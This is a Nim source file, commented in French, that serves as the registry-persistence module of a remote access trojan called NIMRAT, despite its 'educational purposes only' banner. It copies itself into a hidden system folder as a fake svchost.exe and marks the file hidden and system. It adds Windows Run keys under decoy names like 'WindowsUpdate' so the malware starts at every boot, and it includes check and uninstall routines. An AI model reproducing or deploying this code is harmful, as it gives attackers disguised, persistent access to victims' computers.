# ============================================================================
# MODULE 2 : REGISTRY PERSISTENCE
# ============================================================================
# Description : Installation de persistence via le registre Windows
# Difficulté  : ⭐⭐ Intermédiaire
# Prérequis   : Droits administrateur recommandés
# Technique   : MITRE ATT&CK T1547.001 (Registry Run Keys)
# ============================================================================

import os, osproc, strutils

# ----------------------------------------------------------------------------
# CONSTANTES
# ----------------------------------------------------------------------------
const
  # Clés de registre pour persistence
  HKCU_RUN = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
  HKLM_RUN = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
  
  # Noms trompeurs pour l'entrée
  FAKE_NAMES = [
    "WindowsUpdate",
    "SystemUpdate",
    "SecurityUpdate",
    "MicrosoftEdgeUpdate",
    "ChromeUpdate"
  ]

# ----------------------------------------------------------------------------
# FONCTION : Vérifier les droits admin
# ----------------------------------------------------------------------------
proc isAdmin(): bool =
  ## Vérifie si on a les droits administrateur
  
  when defined(windows):
    try:
      let testFile = r"C:\Windows\System32\test_admin.tmp"
      writeFile(testFile, "test")
      removeFile(testFile)
      return true
    except:
      return false
  else:
    return false

# ----------------------------------------------------------------------------
# FONCTION : Copier vers un emplacement sécurisé
# ----------------------------------------------------------------------------
proc installToSecureLocation(): string =
  ## Copie l'exécutable vers un emplacement difficile à trouver
  
  # Emplacement cible (dossier système)
  let targetDir = r"C:\ProgramData\Microsoft\Windows\SystemData"
  let targetPath = targetDir & r"\svchost.exe"  # Nom trompeur
  
  # Chemin actuel de l'exe
  let currentPath = getAppFilename()
  
  try:
    # Créer le dossier s'il n'existe pas
    if not dirExists(targetDir):
      createDir(targetDir)
      echo "[+] Created directory: ", targetDir
    
    # Copier l'exe
    copyFile(currentPath, targetPath)
    echo "[+] Copied to: ", targetPath
    
    # Cacher le fichier et le dossier
    discard execShellCmd("attrib +h +s " & targetDir)
    discard execShellCmd("attrib +h +s " & targetPath)
    echo "[+] File hidden with system attributes"
    
    return targetPath
    
  except Exception as e:
    echo "[-] Failed to install: ", e.msg
    return ""

# ----------------------------------------------------------------------------
# FONCTION : Ajouter persistence HKCU (User)
# ----------------------------------------------------------------------------
proc addHKCUPersistence(exePath: string): bool =
  ## Ajoute une clé dans HKEY_CURRENT_USER (pas besoin d'admin)
  
  let valueName = FAKE_NAMES[0]  # WindowsUpdate
  
  let cmd = "reg add \"" & HKCU_RUN & "\" /v " & valueName & 
            " /t REG_SZ /d \"" & exePath & "\" /f"
  
  try:
    let output = execShellCmd(cmd)
    if output == 0:
      echo "[+] Added HKCU persistence: ", valueName
      return true
    else:
      echo "[-] Failed to add HKCU persistence"
      return false
  except:
    echo "[-] Exception adding HKCU persistence"
    return false

# ----------------------------------------------------------------------------
# FONCTION : Ajouter persistence HKLM (System) - Nécessite Admin
# ----------------------------------------------------------------------------
proc addHKLMPersistence(exePath: string): bool =
  ## Ajoute une clé dans HKEY_LOCAL_MACHINE (nécessite admin)
  
  if not isAdmin():
    echo "[-] Need admin rights for HKLM persistence"
    return false
  
  let valueName = FAKE_NAMES[1]  # SystemUpdate
  
  let cmd = "reg add \"" & HKLM_RUN & "\" /v " & valueName & 
            " /t REG_SZ /d \"" & exePath & "\" /f"
  
  try:
    let output = execShellCmd(cmd)
    if output == 0:
      echo "[+] Added HKLM persistence: ", valueName
      return true
    else:
      echo "[-] Failed to add HKLM persistence"
      return false
  except:
    echo "[-] Exception adding HKLM persistence"
    return false

# ----------------------------------------------------------------------------
# FONCTION : Vérifier si déjà installé
# ----------------------------------------------------------------------------
proc checkIfInstalled(): bool =
  ## Vérifie si la persistence est déjà installée
  
  try:
    # Vérifier HKCU
    let hkcuQuery = execProcess("reg query \"" & HKCU_RUN & "\" /v " & FAKE_NAMES[0])
    if FAKE_NAMES[0] in hkcuQuery:
      echo "[*] Already installed in HKCU"
      return true
    
    # Vérifier HKLM
    let hklmQuery = execProcess("reg query \"" & HKLM_RUN & "\" /v " & FAKE_NAMES[1])
    if FAKE_NAMES[1] in hklmQuery:
      echo "[*] Already installed in HKLM"
      return true
    
    return false
  except:
    return false

# ----------------------------------------------------------------------------
# FONCTION : Désinstallation (pour nettoyage)
# ----------------------------------------------------------------------------
proc uninstall(): bool =
  ## Retire la persistence (pour tests/nettoyage)
  
  echo "[*] Uninstalling persistence..."
  
  var success = true
  
  # Retirer HKCU
  try:
    discard execShellCmd("reg delete \"" & HKCU_RUN & "\" /v " & FAKE_NAMES[0] & " /f")
    echo "[+] Removed HKCU entry"
  except:
    echo "[-] Failed to remove HKCU entry"
    success = false
  
  # Retirer HKLM (si admin)
  if isAdmin():
    try:
      discard execShellCmd("reg delete \"" & HKLM_RUN & "\" /v " & FAKE_NAMES[1] & " /f")
      echo "[+] Removed HKLM entry"
    except:
      echo "[-] Failed to remove HKLM entry"
      success = false
  
  # Supprimer le fichier copié
  try:
    let targetPath = r"C:\ProgramData\Microsoft\Windows\SystemData\svchost.exe"
    if fileExists(targetPath):
      removeFile(targetPath)
      echo "[+] Removed installed file"
  except:
    echo "[-] Failed to remove installed file"
    success = false
  
  return success

# ============================================================================
# MAIN : Point d'entrée
# ============================================================================
when isMainModule:
  echo "\n" & "=" .repeat(60)
  echo "  NIMRAT - Registry Persistence Module"
  echo "  Educational purposes only - v1.0"
  echo "=" .repeat(60) & "\n"
  
  # Menu
  echo "Options:"
  echo "  1) Install persistence"
  echo "  2) Uninstall persistence"
  echo "  3) Check if installed"
  echo "  4) Exit"
  echo ""
  
  stdout.write("Choose option [1-4]: ")
  let choice = readLine(stdin)
  
  case choice
  of "1":
    echo "\n[*] Starting installation..."
    
    # Vérifier si déjà installé
    if checkIfInstalled():
      echo "[!] Persistence already installed"
      echo "[*] Exiting..."
    else:
      # Copier vers emplacement sécurisé
      let securePath = installToSecureLocation()
      
      if securePath.len > 0:
        # Ajouter persistence
        discard addHKCUPersistence(securePath)
        
        if isAdmin():
          discard addHKLMPersistence(securePath)
        else:
          echo "[!] Not admin - HKLM persistence skipped"
        
        echo "\n[+] Installation complete!"
        echo "[*] Malware will run at every system boot"
      else:
        echo "\n[-] Installation failed"
  
  of "2":
    echo "\n[*] Starting uninstallation..."
    if uninstall():
      echo "\n[+] Uninstallation complete"
    else:
      echo "\n[-] Uninstallation had errors"
  
  of "3":
    echo "\n[*] Checking installation status..."
    if checkIfInstalled():
      echo "[+] Persistence is INSTALLED"
    else:
      echo "[-] Persistence is NOT installed"
  
  of "4":
    echo "\n[*] Exiting..."
  
  else:
    echo "\n[-] Invalid choice"
  
  echo ""
